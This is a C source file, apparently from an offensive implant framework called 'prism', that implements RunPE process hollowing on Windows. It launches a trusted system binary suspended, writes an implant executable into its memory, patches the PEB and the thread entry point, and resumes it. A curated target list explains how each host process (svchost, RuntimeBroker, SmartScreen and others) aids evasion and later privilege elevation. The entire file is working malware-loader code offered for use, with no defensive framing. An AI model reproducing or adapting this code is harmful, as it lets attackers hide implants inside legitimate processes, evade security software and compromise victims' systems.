#include "../../include/prism.h"
#include <winternl.h>

// Diagnostic logging — uses trace_write from main.c so runpe_hollow's
// progress lands in the same build/prism_trace.log. No-op when
// PRISM_DEBUG is off.
#ifdef PRISM_DEBUG
extern void trace_write(const char* msg);
#define RUNPE_LOG(msg) do { trace_write(msg); } while (0)
#else
#define RUNPE_LOG(msg) do { (void)(msg); } while (0)
#endif

// RunPE / Process Hollowing
//
// Creates a suspended legitimate process, unmaps its image, maps our implant
// PE into its address space, fixes up the entry point, and resumes.
// The implant runs inside a trusted process (e.g. svchost.exe, RuntimeBroker.exe)
// which aids both evasion and future elevation.
//
// Target selection strategy for elevation potential:
//   - svchost.exe:       runs under many service accounts, some with SeImpersonatePrivilege
//   - RuntimeBroker.exe: runs as the logged-in user, medium integrity, blend with existing instances
//   - dllhost.exe:       COM surrogate, common and unremarkable
//   - explorer.exe:      user context, always running

typedef NTSTATUS(NTAPI* NtQueryInformationProcess_t)(
    HANDLE, PROCESSINFOCLASS, PVOID, ULONG, PULONG);
typedef NTSTATUS(NTAPI* NtUnmapViewOfSection_t)(HANDLE, PVOID);
typedef NTSTATUS(NTAPI* NtReadVirtualMemory_t)(
    HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
typedef NTSTATUS(NTAPI* NtWriteVirtualMemory_t)(
    HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);

typedef struct {
    const char*  name;
    const WCHAR* path;
    const char*  notes;
} HOLLOW_TARGET;

static const HOLLOW_TARGET g_targets[] = {
    { "svchost",       L"C:\\Windows\\System32\\svchost.exe -k netsvcs",
      "service host — SeImpersonatePrivilege if spawned under a service account" },
    { "runtimebroker", L"C:\\Windows\\System32\\RuntimeBroker.exe",
      "UWP broker — medium integrity, many legitimate instances" },
    { "dllhost",       L"C:\\Windows\\System32\\dllhost.exe",
      "COM surrogate — short-lived process, blends well" },
    { "explorer",      L"C:\\Windows\\explorer.exe",
      "shell — always running per session, blends with normal activity" },
    { "taskhostw",     L"C:\\Windows\\System32\\taskhostw.exe",
      "task scheduler host — multiple instances normal" },
    { "sihost",        L"C:\\Windows\\System32\\sihost.exe",
      "shell infrastructure host — user session, always present" },
    { "smartscreen",   L"C:\\Windows\\System32\\smartscreen.exe",
      "Defender SmartScreen — runs as user, ironic cover" },
    { "notepad",       L"C:\\Windows\\System32\\notepad.exe",
      "fallback — always present, no special privileges but reliable" },
    { NULL, NULL, NULL }
};

static const HOLLOW_TARGET* find_target(const char* name) {
    for (int i = 0; g_targets[i].name; i++) {
        if (_stricmp(g_targets[i].name, name) == 0)
            return &g_targets[i];
    }
    return NULL;
}

static BOOL resolve_nt_procs(NtQueryInformationProcess_t* pNtQIP,
                            NtUnmapViewOfSection_t* pNtUnmap,
                            NtReadVirtualMemory_t* pNtRead,
                            NtWriteVirtualMemory_t* pNtWrite) {
    HMODULE hNtdll = resolve_ntdll();
    if (!hNtdll) return FALSE;

    *pNtQIP    = (NtQueryInformationProcess_t)resolve_get_proc(hNtdll, "NtQueryInformationProcess");
    *pNtUnmap  = (NtUnmapViewOfSection_t)resolve_get_proc(hNtdll, "NtUnmapViewOfSection");
    *pNtRead   = (NtReadVirtualMemory_t)resolve_get_proc(hNtdll, "NtReadVirtualMemory");
    *pNtWrite  = (NtWriteVirtualMemory_t)resolve_get_proc(hNtdll, "NtWriteVirtualMemory");

    return (*pNtQIP && *pNtUnmap && *pNtRead && *pNtWrite);
}

// Perform process hollowing:
// 1. Create target process suspended
// 2. Read its PEB to find image base
// 3. Unmap the original image
// 4. Allocate memory at preferred base (or relocated)
// 5. Write PE headers + sections
// 6. Fix relocations if rebased
// 7. Update PEB.ImageBaseAddress
// 8. Set thread context entry point
// 9. Resume
BOOL runpe_hollow(PBYTE payload_pe, DWORD payload_size, const char* target_name, DWORD* out_pid) {
    NtQueryInformationProcess_t pNtQIP;
    NtUnmapViewOfSection_t pNtUnmap;
    NtReadVirtualMemory_t pNtRead;
    NtWriteVirtualMemory_t pNtWrite;

    if (!resolve_nt_procs(&pNtQIP, &pNtUnmap, &pNtRead, &pNtWrite)) {
        RUNPE_LOG("runpe: resolve_nt_procs FAILED (resolve_init not called?)");
        return FALSE;
    }

    // Validate payload PE and that its headers fit in the supplied buffer.
    if (!payload_pe || payload_size < sizeof(IMAGE_DOS_HEADER)) {
        RUNPE_LOG("runpe: payload too small");
        return FALSE;
    }
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)payload_pe;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) {
        RUNPE_LOG("runpe: bad DOS signature");
        return FALSE;
    }
    if ((DWORD)dos->e_lfanew > payload_size - sizeof(IMAGE_NT_HEADERS)) {
        RUNPE_LOG("runpe: e_lfanew out of bounds");
        return FALSE;
    }

    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)(payload_pe + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) {
        RUNPE_LOG("runpe: bad NT signature");
        return FALSE;
    }

    DWORD image_size = nt->OptionalHeader.SizeOfImage;
    if (image_size == 0 || image_size > (256 * 1024 * 1024)) {
        RUNPE_LOG("runpe: bad SizeOfImage");
        return FALSE;
    }

    // Validate the section table lies within the payload.
    PIMAGE_SECTION_HEADER section = IMAGE_FIRST_SECTION(nt);
    DWORD section_table_bytes = (DWORD)nt->FileHeader.NumberOfSections * sizeof(IMAGE_SECTION_HEADER);
    if ((PBYTE)section < payload_pe ||
        (PBYTE)section + section_table_bytes > payload_pe + payload_size) {
        RUNPE_LOG("runpe: section table out of bounds");
        return FALSE;
    }

    // Find target process path
    const HOLLOW_TARGET* target = find_target(target_name);
    WCHAR cmdline[MAX_PATH];
    if (target) {
        wcsncpy(cmdline, target->path, MAX_PATH - 1);
        cmdline[MAX_PATH - 1] = L'\0';
    } else {
        // Treat as a custom path
        if (!MultiByteToWideChar(CP_ACP, 0, target_name, -1, cmdline, MAX_PATH)) {
            // Conversion failed — cmdline is uninitialized, abort cleanly.
            return FALSE;
        }
    }

    // Create suspended process
    STARTUPINFOW si = { 0 };
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi = { 0 };

    if (!CreateProcessW(NULL, cmdline, NULL, NULL, FALSE,
                        CREATE_SUSPENDED | CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        RUNPE_LOG("runpe: CreateProcessW FAILED");
        return FALSE;
    }
    RUNPE_LOG("runpe: child created suspended");

    // Get PEB address
    PROCESS_BASIC_INFORMATION pbi = { 0 };
    ULONG pbi_len;
    if (pNtQIP(pi.hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &pbi_len) != 0) {
        RUNPE_LOG("runpe: NtQueryInformationProcess PEB FAILED");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }

    // Read original image base from PEB. The ImageBaseAddress field lives at a
    // different offset per architecture: 0x08 on x86, 0x10 on x64.
#ifdef _WIN64
    PVOID peb_image_base_addr = (PBYTE)pbi.PebBaseAddress + 0x10;
#else
    PVOID peb_image_base_addr = (PBYTE)pbi.PebBaseAddress + 0x08;
#endif
    ULONG_PTR orig_image_base = 0;
    SIZE_T bytes_read;
    NTSTATUS st = pNtRead(pi.hProcess, peb_image_base_addr, &orig_image_base,
                          sizeof(orig_image_base), &bytes_read);
    if (st != 0 || bytes_read != sizeof(orig_image_base)) {
        RUNPE_LOG("runpe: read PEB.ImageBase FAILED");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    RUNPE_LOG("runpe: PEB.ImageBase read OK");

    // Host image is deliberately NOT unmapped — LdrInitializeThunk on resume
    // runs against the still-mapped host, and unmapping it breaks loader init
    // for COM surrogates like dllhost (0xC0000142). If our preferred base
    // collides with the host's, VirtualAllocEx fails and we fall to NULL.
    ULONG_PTR preferred_base = nt->OptionalHeader.ImageBase;

    LPVOID remote_base = VirtualAllocEx(pi.hProcess, (LPVOID)preferred_base,
                                        image_size, MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    BOOL rebased = FALSE;
    if (!remote_base) {
        RUNPE_LOG("runpe: preferred base unavailable, trying NULL (will rebase)");
        remote_base = VirtualAllocEx(pi.hProcess, NULL, image_size,
                                     MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
        if (!remote_base) {
            RUNPE_LOG("runpe: VirtualAllocEx NULL FAILED");
            TerminateProcess(pi.hProcess, 1);
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            return FALSE;
        }
        rebased = TRUE;
    }
    RUNPE_LOG(rebased ? "runpe: allocated (rebased)" : "runpe: allocated at preferred base");

    // Write PE headers
    SIZE_T bytes_written;
    if (pNtWrite(pi.hProcess, remote_base, payload_pe,
                 nt->OptionalHeader.SizeOfHeaders, &bytes_written) != 0) {
        RUNPE_LOG("runpe: write PE headers FAILED");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    RUNPE_LOG("runpe: PE headers written");

    // Write sections (bounds-checked against payload_size)
    for (WORD i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        if (section[i].SizeOfRawData == 0) continue;
        DWORD64 src_end = (DWORD64)section[i].PointerToRawData + section[i].SizeOfRawData;
        DWORD64 dst_end = (DWORD64)section[i].VirtualAddress + section[i].SizeOfRawData;
        if (src_end > (DWORD64)payload_size) continue;
        if (dst_end > (DWORD64)image_size) continue;

        LPVOID dest = (PBYTE)remote_base + section[i].VirtualAddress;
        pNtWrite(pi.hProcess, dest,
                 payload_pe + section[i].PointerToRawData,
                 section[i].SizeOfRawData, &bytes_written);
    }

    // Fix relocations if rebased
    if (rebased) {
        ULONG_PTR delta = (ULONG_PTR)remote_base - preferred_base;
        PIMAGE_DATA_DIRECTORY reloc_dir = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
        if (reloc_dir->Size > 0) {
            DWORD reloc_offset = reloc_dir->VirtualAddress;
            DWORD reloc_end = reloc_offset + reloc_dir->Size;

            while (reloc_offset + sizeof(IMAGE_BASE_RELOCATION) <= reloc_end) {
                IMAGE_BASE_RELOCATION block = { 0 };
                pNtRead(pi.hProcess, (PBYTE)remote_base + reloc_offset,
                        &block, sizeof(block), &bytes_read);

                // Guard against SizeOfBlock == 0 (infinite loop) and underflow.
                if (block.SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION)) break;
                if (reloc_offset + block.SizeOfBlock > reloc_end) break;

                DWORD entry_count = (block.SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
                // Overflow-safe allocation.
                SIZE_T alloc_bytes = (SIZE_T)entry_count * sizeof(WORD);
                WORD* entries = (WORD*)HeapAlloc(GetProcessHeap(), 0, alloc_bytes);
                if (!entries) break;

                pNtRead(pi.hProcess,
                        (PBYTE)remote_base + reloc_offset + sizeof(IMAGE_BASE_RELOCATION),
                        entries, (SIZE_T)entry_count * sizeof(WORD), &bytes_read);

                for (DWORD j = 0; j < entry_count; j++) {
                    WORD type = entries[j] >> 12;
                    WORD offset = entries[j] & 0xFFF;
                    PVOID patch_addr = (PBYTE)remote_base + block.VirtualAddress + offset;

                    if (type == IMAGE_REL_BASED_DIR64) {
                        ULONGLONG val = 0;
                        pNtRead(pi.hProcess, patch_addr, &val, sizeof(val), &bytes_read);
                        val += (ULONGLONG)delta;
                        pNtWrite(pi.hProcess, patch_addr, &val, sizeof(val), &bytes_written);
                    } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                        DWORD val = 0;
                        pNtRead(pi.hProcess, patch_addr, &val, sizeof(val), &bytes_read);
                        val += (DWORD)delta;
                        pNtWrite(pi.hProcess, patch_addr, &val, sizeof(val), &bytes_written);
                    }
                }
                HeapFree(GetProcessHeap(), 0, entries);
                reloc_offset += block.SizeOfBlock;
            }
        }
    }

    // Update PEB.ImageBaseAddress to point to our new image
    pNtWrite(pi.hProcess, peb_image_base_addr, &remote_base, sizeof(remote_base), &bytes_written);
    RUNPE_LOG("runpe: PEB.ImageBase updated");

    // Set thread entry point
    CONTEXT ctx = { 0 };
    ctx.ContextFlags = CONTEXT_FULL;
    if (!GetThreadContext(pi.hThread, &ctx)) {
        RUNPE_LOG("runpe: GetThreadContext FAILED");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }

#ifdef _WIN64
    ctx.Rcx = (ULONG_PTR)remote_base + nt->OptionalHeader.AddressOfEntryPoint;
#else
    ctx.Eax = (ULONG_PTR)remote_base + nt->OptionalHeader.AddressOfEntryPoint;
#endif

    if (!SetThreadContext(pi.hThread, &ctx)) {
        RUNPE_LOG("runpe: SetThreadContext FAILED");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }

    // Resume execution
    if (ResumeThread(pi.hThread) == ((DWORD)-1)) {
        RUNPE_LOG("runpe: ResumeThread FAILED");
        TerminateProcess(pi.hProcess, 1);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return FALSE;
    }
    RUNPE_LOG("runpe: child resumed, hollowing complete");

    if (out_pid) *out_pid = pi.dwProcessId;

    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    return TRUE;
}
